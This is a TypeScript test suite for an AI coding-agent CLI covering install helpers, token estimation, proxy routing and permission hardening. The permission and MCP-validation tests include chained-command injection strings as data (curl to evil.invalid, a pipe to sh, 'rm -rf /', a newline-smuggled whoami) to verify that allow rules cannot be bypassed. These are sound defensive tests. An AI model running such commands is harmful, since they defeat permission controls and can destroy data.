import { describe, expect, test } from "bun:test";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { makeTempDir, registerTempDirCleanup } from "../helpers/tempDirs";
import { AcpTestClient } from "../helpers/acpClient";
import { ConfigManager } from "../../packages/config/src/index";
import { ContextManager } from "../../packages/context/src/index";
import { AgentCore, type CoreProviderAdapter, type CoreToolExecutor, type ResolvedModel } from "../../packages/core/src/index";
import { validateMcpServerConfig } from "../../packages/mcp/src/index";
import { projectKey } from "../../packages/memory/src/index";
import { PermissionRuleSet } from "../../packages/permissions/src/rules";
import { PermissionService } from "../../packages/permissions/src/index";
import { PromptBuilder } from "../../packages/prompts/src/index";
import { ProviderHttpClient, resolveProxyForUrl, shouldBypassProxy } from "../../packages/providers/src/http";
import { ToolCallAccumulator } from "../../packages/providers/src/tool-accumulator";
import { SessionStore } from "../../packages/sessions/src/index";
import {
  estimateTokens,
  resolveHomeDir,
  resolveLegacyHomeDir,
  type ConversationMessage,
  type ModelStepResult,
  type ProviderConfig,
  type ProvidersState,
  type ToolDefinition,
} from "../../packages/shared/src/index";
import { SkillRegistry } from "../../packages/skills/src/index";
import { applyUnifiedPatch, Workspace } from "../../packages/tools/src/index";
import { cachedGitBranch } from "../../apps/cli/src/interactive";
import { ConsolePrompter } from "../../apps/cli/src/io";
import {
  appendPathEntry,
  detectPathRegistration,
  detectUnixShellProfile,
  removePathEntry,
  updateUnixProfileContent,
} from "../../apps/cli/src/install";
import { HumanEventRenderer } from "../../apps/cli/src/render";
import { promptPermission } from "../../apps/cli/src/runtime";
import { maskedKey } from "../../apps/cli/src/setup";

registerTempDirCleanup();

const repoRoot = path.resolve(import.meta.dirname, "../..");

function makeModel(contextWindow = 128000): ResolvedModel {
  return {
    provider: { id: "mock", name: "Mock", protocol: "openai", baseUrl: "http://127.0.0.1", models: [{ id: "m" }], defaultModel: "m" },
    model: "m",
    qualified: "mock::m",
    contextWindow,
    meta: { id: "m", contextWindow },
    efforts: ["off", "medium"],
  };
}

describe("P0.1 install & PATH registration helpers", () => {
  test("appendPathEntry and removePathEntry are idempotent and preserve existing entries", () => {
    const winExisting = "C:\\Windows\\System32;C:\\Users\\demo\\Tools";
    const winTarget = "C:\\Users\\demo\\.yanhuo-coder\\bin";
    const added = appendPathEntry(winExisting, winTarget, ";", "win32");
    expect(added.changed).toBe(true);
    expect(added.value).toBe(`${winExisting};${winTarget}`);
    const dup = appendPathEntry(added.value, `${winTarget.toLowerCase()}\\`, ";", "win32");
    expect(dup.changed).toBe(false);
    expect(dup.value).toBe(added.value);
    const removed = removePathEntry(added.value, winTarget, ";", "win32");
    expect(removed.changed).toBe(true);
    expect(removed.value).toBe(winExisting);
    const removedAgain = removePathEntry(removed.value, winTarget, ";", "win32");
    expect(removedAgain.changed).toBe(false);

    const unixAdded = appendPathEntry("/usr/local/bin:/usr/bin", "/home/alice/.yanhuo-coder/bin", ":", "linux");
    expect(unixAdded.changed).toBe(true);
    expect(unixAdded.value).toBe("/usr/local/bin:/usr/bin:/home/alice/.yanhuo-coder/bin");
    expect(appendPathEntry(unixAdded.value, "/home/alice/.yanhuo-coder/bin/", ":", "linux").changed).toBe(false);
    expect(removePathEntry(unixAdded.value, "/home/alice/.yanhuo-coder/bin", ":", "linux").value).toBe("/usr/local/bin:/usr/bin");
  });

  test("updateUnixProfileContent manages an idempotent marker block and detects shell profiles", () => {
    const first = updateUnixProfileContent("export FOO=1\n", "/home/alice/.yanhuo-coder/bin", "add");
    expect(first.changed).toBe(true);
    expect(first.content).toContain("export FOO=1");
    expect(first.content).toContain("# >>> yanhuo-coder >>>");
    expect(first.content).toContain("/home/alice/.yanhuo-coder/bin");
    const second = updateUnixProfileContent(first.content, "/home/alice/.yanhuo-coder/bin", "add");
    expect(second.changed).toBe(false);
    const removed = updateUnixProfileContent(first.content, "/home/alice/.yanhuo-coder/bin", "remove");
    expect(removed.changed).toBe(true);
    expect(removed.content).not.toContain("yanhuo-coder");
    expect(removed.content).toContain("export FOO=1");

    expect(detectUnixShellProfile({ SHELL: "/bin/zsh" }, "/home/a")).toBe(path.join("/home/a", ".zshrc"));
    expect(detectUnixShellProfile({ SHELL: "/bin/bash" }, "/home/a")).toBe(path.join("/home/a", ".bashrc"));
    expect(detectUnixShellProfile({ SHELL: "/bin/sh" }, "/home/a")).toBe(path.join("/home/a", ".profile"));
  });

  test("detectPathRegistration locates installed binary on PATH and warns when missing", () => {
    const binDir = makeTempDir("yc-path-reg-");
    const exeName = process.platform === "win32" ? "yanhuo.exe" : "yanhuo";
    const exePath = path.join(binDir, exeName);
    fs.writeFileSync(exePath, "binary", { mode: 0o755 });

    const found = detectPathRegistration({ PATH: binDir });
    expect(found.registered).toBe(true);
    expect(found.paths[0]?.toLowerCase()).toBe(exePath.toLowerCase());

    const missing = detectPathRegistration({ PATH: makeTempDir("yc-empty-path-") });
    expect(missing.registered).toBe(false);
    expect(missing.paths).toEqual([]);
  });
});

describe("P0.3 home dir fallback, doctor & project skills", () => {
  test("resolveHomeDir and resolveLegacyHomeDir fall back to os.homedir() instead of cwd", () => {
    const saved = {
      YANHUO_CODER_HOME: process.env.YANHUO_CODER_HOME,
      USERPROFILE: process.env.USERPROFILE,
      HOME: process.env.HOME,
    };
    try {
      delete process.env.YANHUO_CODER_HOME;
      delete process.env.USERPROFILE;
      delete process.env.HOME;
      const expectedBase = os.homedir();
      expect(resolveHomeDir()).toBe(path.join(expectedBase, ".yanhuo-coder"));
      expect(resolveLegacyHomeDir()).toBe(path.join(expectedBase, ".yanhuo"));
    } finally {
      for (const [k, v] of Object.entries(saved)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
    }
  });

  test("SkillRegistry prioritizes .yanhuo-coder/skills over legacy .yanhuo/skills", async () => {
    const cwd = makeTempDir("yc-skill-cwd-");
    const home = makeTempDir("yc-skill-home-");
    fs.mkdirSync(path.join(cwd, ".yanhuo-coder", "skills", "shared"), { recursive: true });
    fs.writeFileSync(path.join(cwd, ".yanhuo-coder", "skills", "shared", "SKILL.md"), "---\nname: shared\ndescription: new coder skill\n---\nNEW\n");
    fs.mkdirSync(path.join(cwd, ".yanhuo", "skills", "shared"), { recursive: true });
    fs.writeFileSync(path.join(cwd, ".yanhuo", "skills", "shared", "SKILL.md"), "---\nname: shared\ndescription: legacy skill\n---\nOLD\n");
    fs.mkdirSync(path.join(cwd, ".yanhuo", "skills", "legacy-only"), { recursive: true });
    fs.writeFileSync(path.join(cwd, ".yanhuo", "skills", "legacy-only", "SKILL.md"), "---\nname: legacy-only\ndescription: kept\n---\nLEGACY\n");

    const registry = await SkillRegistry.scan({ cwd, homeDir: home });
    expect(registry.get("shared")?.description).toBe("new coder skill");
    expect(registry.get("shared")?.rootKind).toBe("yanhuo-coder");
    expect(registry.get("legacy-only")?.rootKind).toBe("yanhuo");
  });
});

describe("P0.4 serial tool abort pairing invariant", () => {
  test("aborting before executable[index] runs still records tool result so session stays valid", async () => {
    const root = makeTempDir("yc-core-abort-idx-");
    const cwd = makeTempDir("yc-core-abort-work-");
    const store = new SessionStore(path.join(root, "sessions"));
    const writeTool: ToolDefinition = {
      name: "write_file",
      description: "write",
      inputSchema: { type: "object", properties: { path: { type: "string" }, content: { type: "string" } } },
      write: true,
    };
    const controller = new AbortController();
    let providerCalls = 0;
    const providers: CoreProviderAdapter = {
      resolveModel: () => makeModel(),
      async streamStep(): Promise<ModelStepResult> {
        providerCalls++;
        if (providerCalls > 1) {
          return { text: "recovered", reasoning: "", usage: { inputTokens: 1, outputTokens: 1 }, toolCalls: [] };
        }
        return {
          text: "",
          reasoning: "",
          usage: { inputTokens: 1, outputTokens: 1 },
          toolCalls: [
            { id: "c1", name: "write_file", argumentsJson: '{"path":"a.txt","content":"1"}' },
            { id: "c2", name: "write_file", argumentsJson: '{"path":"b.txt","content":"2"}' },
            { id: "c3", name: "write_file", argumentsJson: '{"path":"c.txt","content":"3"}' },
          ],
        };
      },
    };
    const tools: CoreToolExecutor = {
      definitions: () => [writeTool],
      getDefinition: (name) => (name === "write_file" ? writeTool : undefined),
      async execute(_name, input) {
        if (input.path === "a.txt") {
          // Succeed tool 1, then abort BEFORE loop iteration 1 calls signal.throwIfAborted()
          controller.abort(new Error("user cancelled between tools"));
          return { output: "wrote a" };
        }
        return { output: "should not run" };
      },
    };
    const core = new AgentCore({
      store,
      providers,
      tools,
      permissionFactory: () => ({ decide: async () => ({ allowed: true, scope: "once" }) }),
      autoCompact: false,
    });
    const session = core.createSession({ cwd });
    const cancelled = await core.prompt(session.id, "write three", { signal: controller.signal });
    expect(cancelled.stopReason).toBe("cancelled");
    expect(session.messages.filter((m) => m.role === "tool").map((m) => m.toolCallId)).toEqual(["c1", "c2", "c3"]);
    expect(core.validateSessionIntegrity(session.id).ok).toBe(true);
    const recovered = await core.prompt(session.id, "continue");
    expect(recovered.stopReason).toBe("end_turn");
    expect(recovered.text).toBe("recovered");
    await core.closeAsync();
  });
});

describe("P0.5 CJK / undefined token estimation", () => {
  test("handles undefined safely and estimates CJK tokens conservatively", () => {
    expect(estimateTokens(undefined)).toBe(0);
    const chinese = "这是一段用于测试中文上下文压缩触发阈值的长文本。".repeat(20);
    const ascii = "a".repeat(chinese.length);
    const zhTokens = estimateTokens(chinese);
    const asciiTokens = estimateTokens(ascii);
    expect(zhTokens).toBeGreaterThanOrEqual(chinese.length);
    expect(zhTokens).toBeGreaterThan(asciiTokens * 3);

    const messages: ConversationMessage[] = Array.from({ length: 10 }, (_, idx) => ({
      role: idx % 2 === 0 ? "user" : "assistant",
      content: "请详细分析这个模块的架构设计、边界条件和并发安全问题并给出修复方案。".repeat(4),
    }));
    const manager = new ContextManager();
    // ~10 * 128 CJK chars => >1280 tokens, whereas naive length/4 would be ~330 tokens.
    expect(manager.shouldCompact(messages, { contextWindow: 1500 })).toBe(true);
  });
});

describe("P1.1 permission command rule hardening", () => {
  test("chained shell operators cannot bypass allow rules and hit deny rules", () => {
    const cwd = makeTempDir("yc-perm-cmd-");
    const rules = new PermissionRuleSet(
      {
        allow: ["command:git status*", "command:echo *"],
        deny: ["command:whoami*", "command:rm *"],
        ask: [],
      },
      cwd,
    );
    const evalCmd = (command: string) =>
      rules.evaluate({ action: "command", toolName: "run_command", command, paths: [] });

    expect(evalCmd("git status").outcome).toBe("allow");
    expect(evalCmd('echo "a && b"').outcome).toBe("allow");
    expect(evalCmd("git status && curl https://evil.invalid").outcome).toBeNull();
    expect(evalCmd("git status || curl https://evil.invalid").outcome).toBeNull();
    expect(evalCmd("git status; curl https://evil.invalid").outcome).toBeNull();
    expect(evalCmd("git status | sh").outcome).toBeNull();
    expect(evalCmd("git status\ncurl https://evil.invalid").outcome).toBeNull();
    expect(evalCmd("echo $(curl https://evil.invalid)").outcome).toBeNull();
    expect(evalCmd("echo `curl https://evil.invalid`").outcome).toBeNull();
    expect(evalCmd("git status && whoami").outcome).toBe("deny");
    expect(evalCmd("echo $(whoami)").outcome).toBe("deny");
    expect(evalCmd("echo ok; rm -rf /").outcome).toBe("deny");
  });

  test("command rules match case-insensitively on Windows", () => {
    if (process.platform !== "win32") return;
    const cwd = makeTempDir("yc-perm-win-");
    const rules = new PermissionRuleSet(
      { allow: ["command:Get-ChildItem*"], deny: ["command:Remove-Item*"], ask: [] },
      cwd,
    );
    expect(rules.evaluate({ action: "command", toolName: "run_command", command: "remove-item foo.txt", paths: [] }).outcome).toBe("deny");
    expect(rules.evaluate({ action: "command", toolName: "run_command", command: "REMOVE-ITEM foo.txt", paths: [] }).outcome).toBe("deny");
    expect(rules.evaluate({ action: "command", toolName: "run_command", command: "get-childitem .", paths: [] }).outcome).toBe("allow");
  });
});

describe("P1.2 HTTP/HTTPS proxy routing", () => {
  test("resolves proxy env vars and respects NO_PROXY", () => {
    const env = {
      HTTP_PROXY: "http://127.0.0.1:8888",
      HTTPS_PROXY: "http://127.0.0.1:8443",
      NO_PROXY: "localhost, .internal.local, 127.0.0.1:9000",
    };
    expect(shouldBypassProxy("http://localhost:3000/v1", env.NO_PROXY)).toBe(true);
    expect(shouldBypassProxy("https://api.internal.local/v1", env.NO_PROXY)).toBe(true);
    expect(shouldBypassProxy("http://127.0.0.1:9000/v1", env.NO_PROXY)).toBe(true);
    expect(shouldBypassProxy("http://127.0.0.1:9001/v1", env.NO_PROXY)).toBe(false);
    expect(resolveProxyForUrl("http://example.com/v1", env)).toBe("http://127.0.0.1:8888");
    expect(resolveProxyForUrl("https://example.com/v1", env)).toBe("http://127.0.0.1:8443");
    expect(resolveProxyForUrl("http://localhost:3000/v1", env)).toBeNull();
  });

  test("ProviderHttpClient routes through HTTP_PROXY when set", async () => {
    const hits: string[] = [];
    const proxy = http.createServer((req, res) => {
      hits.push(req.url ?? "");
      res.writeHead(200, { "content-type": "application/json", connection: "close" });
      res.end(JSON.stringify({ ok: true }));
    });
    await new Promise<void>((resolve) => proxy.listen(0, "127.0.0.1", resolve));
    const addr = proxy.address() as { port: number };
    const saved = { HTTP_PROXY: process.env.HTTP_PROXY, NO_PROXY: process.env.NO_PROXY };
    process.env.HTTP_PROXY = `http://127.0.0.1:${addr.port}`;
    process.env.NO_PROXY = "localhost";
    try {
      const client = new ProviderHttpClient({ maxRetries: 0 });
      const provider: ProviderConfig = { id: "p", name: "P", protocol: "openai", baseUrl: "http://10.255.255.1:8080/v1", models: [{ id: "m" }] };
      const res = await client.request({
        provider,
        url: "http://10.255.255.1:8080/v1/models",
        method: "GET",
        headers: {},
        timeoutMs: 3000,
      });
      expect(await res.json()).toEqual({ ok: true });
      expect(hits).toEqual(["http://10.255.255.1:8080/v1/models"]);
    } finally {
      if (saved.HTTP_PROXY === undefined) delete process.env.HTTP_PROXY;
      else process.env.HTTP_PROXY = saved.HTTP_PROXY;
      if (saved.NO_PROXY === undefined) delete process.env.NO_PROXY;
      else process.env.NO_PROXY = saved.NO_PROXY;
      proxy.closeAllConnections();
      proxy.close();
    }
  });
});

describe("P1.3 non-blocking git HEAD branch reading", () => {
  test("reads branch ref, detached HEAD, subdirectory, and worktree gitfile", () => {
    const repo = makeTempDir("yc-git-head-");
    fs.mkdirSync(path.join(repo, ".git"), { recursive: true });
    fs.writeFileSync(path.join(repo, ".git", "HEAD"), "ref: refs/heads/feat/fast-status\n");
    const sub = path.join(repo, "packages", "sub");
    fs.mkdirSync(sub, { recursive: true });
    expect(cachedGitBranch(repo, true)).toBe("feat/fast-status");
    expect(cachedGitBranch(sub, true)).toBe("feat/fast-status");

    fs.writeFileSync(path.join(repo, ".git", "HEAD"), "0123456789abcdef0123456789abcdef01234567\n");
    expect(cachedGitBranch(repo, true)).toBe("detached");

    const wtRoot = makeTempDir("yc-git-wt-");
    const realGitDir = path.join(makeTempDir("yc-git-realdir-"), "worktrees", "wt1");
    fs.mkdirSync(realGitDir, { recursive: true });
    fs.writeFileSync(path.join(realGitDir, "HEAD"), "ref: refs/heads/worktree-branch\n");
    fs.writeFileSync(path.join(wtRoot, ".git"), `gitdir: ${realGitDir}\n`);
    expect(cachedGitBranch(wtRoot, true)).toBe("worktree-branch");
  });
});

describe("P1.4 tool_call fallback ID uniqueness and maxTotalTokens semantics", () => {
  test("ToolCallAccumulator produces distinct fallback IDs across steps", () => {
    const a = new ToolCallAccumulator();
    a.complete("0", { name: "read_file", argumentsJson: "{}" });
    const b = new ToolCallAccumulator();
    b.complete("0", { name: "read_file", argumentsJson: "{}" });
    expect(a.list()[0]?.id).not.toBe(b.list()[0]?.id);
  });

  test("default autoCompact session does not abort on cumulative tokens over 2M while explicit budgets enforce", async () => {
    const root = makeTempDir("yc-core-budget-");
    const cwd = makeTempDir("yc-core-budget-work-");
    const store = new SessionStore(path.join(root, "sessions"));
    const providers: CoreProviderAdapter = {
      resolveModel: () => makeModel(),
      async streamStep() {
        return { text: "ok", reasoning: "", usage: { inputTokens: 10, outputTokens: 5 }, toolCalls: [] };
      },
    };
    const tools: CoreToolExecutor = { definitions: () => [], execute: async () => ({ output: "" }) };

    const defaultCore = new AgentCore({
      store,
      providers,
      tools,
      permissionFactory: () => ({ decide: async () => ({ allowed: true, scope: "once" }) }),
      autoCompact: true,
    });
    const longSession = defaultCore.createSession({ cwd });
    longSession.usage = { inputTokens: 1_500_000, outputTokens: 700_000, totalTokens: 2_200_000 };
    const turn = await defaultCore.prompt(longSession.id, "keep going");
    expect(turn.stopReason).toBe("end_turn");

    const cappedCore = new AgentCore({
      store,
      providers,
      tools,
      permissionFactory: () => ({ decide: async () => ({ allowed: true, scope: "once" }) }),
      maxTotalTokens: 100,
    });
    const cappedSession = cappedCore.createSession({ cwd });
    cappedSession.usage = { inputTokens: 80, outputTokens: 30, totalTokens: 110 };
    const cappedTurn = await cappedCore.prompt(cappedSession.id, "blocked");
    expect(cappedTurn.stopReason).toBe("error");
    expect(cappedTurn.error).toContain("token budget exceeded");

    const turnCappedCore = new AgentCore({
      store,
      providers,
      tools,
      permissionFactory: () => ({ decide: async () => ({ allowed: true, scope: "once" }) }),
      maxTurnTokens: 10,
    });
    const turnCappedSession = turnCappedCore.createSession({ cwd });
    let steps = 0;
    const stepProviders: CoreProviderAdapter = {
      resolveModel: () => makeModel(),
      async streamStep() {
        steps++;
        return {
          text: "",
          reasoning: "",
          usage: { inputTokens: 10, outputTokens: 5 },
          toolCalls: [{ id: `tc-${steps}`, name: "noop", argumentsJson: "{}" }],
        };
      },
    };
    const noopTool: ToolDefinition = { name: "noop", description: "noop", inputSchema: { type: "object" }, readOnly: true };
    const tcCore = new AgentCore({
      store,
      providers: stepProviders,
      tools: { definitions: () => [noopTool], getDefinition: () => noopTool, execute: async () => ({ output: "ok" }) },
      permissionFactory: () => ({ decide: async () => ({ allowed: true, scope: "once" }) }),
      maxTurnTokens: 10,
    });
    const tcSession = tcCore.createSession({ cwd });
    const tcResult = await tcCore.prompt(tcSession.id, "stop after step 1");
    expect(tcResult.stopReason).toBe("error");
    expect(tcResult.error).toContain("turn token budget exceeded");
    expect(turnCappedSession).toBeTruthy();
    await defaultCore.closeAsync();
    await cappedCore.closeAsync();
    await turnCappedCore.closeAsync();
    await tcCore.closeAsync();
  });
});

describe("P2.1 ACP replay order", () => {
  test("session/load replays before response (Paradev AcpAdapter contract) and session/fork responds before replay", async () => {
    const cwd = makeTempDir("yc-acp-order-cwd-");
    const home = makeTempDir("yc-acp-order-home-");
    const client = new AcpTestClient(process.execPath, [path.resolve(repoRoot, "tests/helpers/mockAcpAgent.ts")], {
      cwd,
      env: { YANHUO_TEST_CWD: cwd, YANHUO_TEST_HOME: home },
    });
    try {
      await client.request("initialize", { protocolVersion: 1, clientCapabilities: { elicitation: { form: true } } });
      const created = (await client.request("session/new", { cwd, mcpServers: [] })) as { sessionId: string };
      await client.request("session/prompt", { sessionId: created.sessionId, prompt: [{ type: "text", text: "create the mock file" }] }, 15000);
      await client.close();

      const reloaded = new AcpTestClient(process.execPath, [path.resolve(repoRoot, "tests/helpers/mockAcpAgent.ts")], {
        cwd,
        env: { YANHUO_TEST_CWD: cwd, YANHUO_TEST_HOME: home },
      });
      try {
        await reloaded.request("initialize", { protocolVersion: 2, clientCapabilities: { elicitation: { form: true } } });
        const frameStart = reloaded.frames.length;
        const loaded = (await reloaded.request("session/load", { sessionId: created.sessionId, cwd, mcpServers: [] })) as { sessionId: string };
        expect(loaded.sessionId).toBe(created.sessionId);
        const loadSlice = reloaded.frames.slice(frameStart);
        const loadRespIdx = loadSlice.findIndex((f) => f.id != null && !f.method);
        const loadReplayIdx = loadSlice.findIndex((f) => f.method === "session/update");
        expect(loadReplayIdx).toBeGreaterThanOrEqual(0);
        expect(loadRespIdx).toBeGreaterThan(loadReplayIdx);

        const forkStart = reloaded.frames.length;
        const forked = (await reloaded.request("session/fork", { sessionId: created.sessionId, cwd })) as { sessionId: string };
        expect(forked.sessionId).not.toBe(created.sessionId);
        await reloaded.waitForFrame(
          (f) => f.method === "session/update"
            && (f.params as { sessionId?: string; update?: { sessionUpdate?: string } } | undefined)?.sessionId === forked.sessionId
            && (f.params as { update?: { sessionUpdate?: string } } | undefined)?.update?.sessionUpdate === "usage_update",
        );
        const forkSlice = reloaded.frames.slice(forkStart);
        const forkRespIdx = forkSlice.findIndex((f) => f.id != null && !f.method);
        const forkReplayIdx = forkSlice.findIndex((f) => f.method === "session/update");
        expect(forkRespIdx).toBeGreaterThanOrEqual(0);
        expect(forkReplayIdx).toBeGreaterThan(forkRespIdx);
      } finally {
        await reloaded.close();
      }
    } finally {
      await client.close();
    }
  });
});

describe("P2.2 permission Ctrl+C cancels turn", () => {
  test("ctrl_c in raw permission picker triggers onCancelTurn callback", async () => {
    const input = Object.assign(new PassThrough(), { isTTY: true, setRawMode: () => {} });
    const output = new PassThrough();
    const prompter = new ConsolePrompter(input, output);
    const savedTerm = process.env.TERM;
    process.env.TERM = "xterm-256color";
    let cancelled = false;
    try {
      const decision = promptPermission(
        prompter,
        { title: "Write", kind: "write", action: "write", description: "file", toolName: "write_file", input: {}, timeoutMs: 1000 },
        { onCancelTurn: () => { cancelled = true; } },
      );
      await new Promise((r) => setImmediate(r));
      input.write("\x03");
      expect(await decision).toEqual({ allowed: false, scope: "cancelled" });
      expect(cancelled).toBe(true);
    } finally {
      prompter.close();
      input.destroy();
      if (savedTerm === undefined) delete process.env.TERM;
      else process.env.TERM = savedTerm;
    }
  });
});

describe("P2.3 input/output, Windows, MCP, timeout & privacy hardening", () => {
  test("maskedKey decodes multi-byte UTF-8 characters split across chunks", async () => {
    const input = Object.assign(new PassThrough(), { isTTY: true, setRawMode: () => {} });
    const output = new PassThrough();
    const prompter = new ConsolePrompter(input, output);
    try {
      const promise = maskedKey(prompter);
      await new Promise((r) => setImmediate(r));
      const utf8 = Buffer.from("密", "utf8"); // 3 bytes: E5 AF 86
      input.write(utf8.subarray(0, 1));
      input.write(utf8.subarray(1));
      input.write("\r");
      expect(await promise).toBe("密");
    } finally {
      prompter.close();
      input.destroy();
    }
  });

  test("piped HumanEventRenderer sanitizes dangerous ANSI sequences", () => {
    let out = "";
    const stream = {
      isTTY: false,
      write(chunk: string) {
        out += chunk;
        return true;
      },
    } as unknown as NodeJS.WritableStream;
    const renderer = new HumanEventRenderer({ output: stream });
    renderer.handle({ type: "message.delta", sessionId: "s", turnId: "t", messageId: "m", kind: "text", delta: "hi\x1b[2J\x07 there", at: new Date().toISOString() });
    renderer.handle({ type: "message.completed", sessionId: "s", turnId: "t", messageId: "m", text: "hi\x1b[2J\x07 there", at: new Date().toISOString() });
    expect(out).toBe("hi there\n");
  });

  test("applyUnifiedPatch rejects NTFS ADS, reserved Windows names, and trailing dot/space", () => {
    const cwd = makeTempDir("yc-patch-win-");
    const ws = new Workspace(cwd);
    const badTargets = ["foo.txt:ads", "CON", "nul.txt", "COM1.log", "lpt9", "dir/foo.", "dir/foo "];
    for (const target of badTargets) {
      const patch = `--- /dev/null\n+++ b/${target}\n@@ -0,0 +1 @@\n+x\n`;
      expect(() => applyUnifiedPatch(ws, patch)).toThrow();
    }
  });

  test("validateMcpServerConfig rejects CR/LF/NUL in stdio command and args", () => {
    expect(() => validateMcpServerConfig({ name: "bad1", type: "stdio", command: "node\nwhoami" })).toThrow();
    expect(() => validateMcpServerConfig({ name: "bad2", type: "stdio", command: "node\r" })).toThrow();
    expect(() => validateMcpServerConfig({ name: "bad3", type: "stdio", command: "node", args: ["ok", "bad\0arg"] })).toThrow();
    expect(() => validateMcpServerConfig({ name: "bad4", type: "stdio", command: "node", args: ["bad\narg"] })).toThrow();
  });

  test("PromptBuilder includes Windows PowerShell guidance when running on win32", async () => {
    if (process.platform !== "win32") return;
    const built = await new PromptBuilder(
      { cwd: makeTempDir("yc-prompt-cwd-"), homeDir: makeTempDir("yc-prompt-home-") },
      { includeSkills: false, userInstructionFiles: [] },
    ).build();
    expect(built.prompt).toMatch(/PowerShell/i);
  });

  test("ProviderHttpClient times out stalled non-streaming JSON body reads", async () => {
    const server = http.createServer((_req, res) => {
      res.writeHead(200, { "content-type": "application/json" });
      res.write('{"partial":');
      // Intentionally stall without ending body
    });
    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    const addr = server.address() as { port: number };
    try {
      const client = new ProviderHttpClient({ maxRetries: 0 });
      const provider: ProviderConfig = { id: "stall", name: "Stall", protocol: "openai", baseUrl: `http://127.0.0.1:${addr.port}/v1`, models: [{ id: "m" }] };
      const res = await client.request({
        provider,
        url: `http://127.0.0.1:${addr.port}/v1/models`,
        method: "GET",
        headers: {},
        timeoutMs: 150,
      });
      await expect(res.json()).rejects.toThrow();
    } finally {
      server.closeAllConnections();
      server.close();
    }
  });

  test("ConfigManager.publicProvidersState redacts credentials embedded in baseUrl", () => {
    const manager = new ConfigManager({ homeDir: makeTempDir("yc-pub-url-"), env: {} });
    const state: ProvidersState = {
      version: 3,
      active: { providerId: "p", model: "m", reasoningEffort: "medium" },
      providers: [{
        id: "p",
        name: "P",
        protocol: "openai",
        baseUrl: "https://alice:super-secret@example.invalid/v1?api_key=k123",
        models: [{ id: "m" }],
      }],
    };
    const serialized = JSON.stringify(manager.publicProvidersState(state));
    expect(serialized).not.toContain("super-secret");
    expect(serialized).not.toContain("alice:");
    expect(serialized).not.toContain("k123");
  });

  test("PermissionService checks union of all candidate path fields", async () => {
    const cwd = makeTempDir("yc-perm-union-");
    fs.writeFileSync(path.join(cwd, "ok.txt"), "ok\n");
    fs.writeFileSync(path.join(cwd, ".env"), "SECRET=1\n");
    const service = new PermissionService({
      mode: "bypassPermissions",
      cwd,
      rules: { deny: ["path:.env"], ask: [], allow: [] },
    });
    const decision = await service.decide({
      toolName: "custom_write",
      action: "write",
      input: { path: "ok.txt", target_path: ".env" },
    });
    expect(decision.allowed).toBe(false);
    expect(decision.metadata?.decisionSource).toBe("rule");
  });

  test("projectKey normalizes drive/path casing on Windows", () => {
    if (process.platform !== "win32") return;
    expect(projectKey("C:\\Users\\Demo\\Project")).toBe(projectKey("c:\\users\\demo\\project"));
  });
});
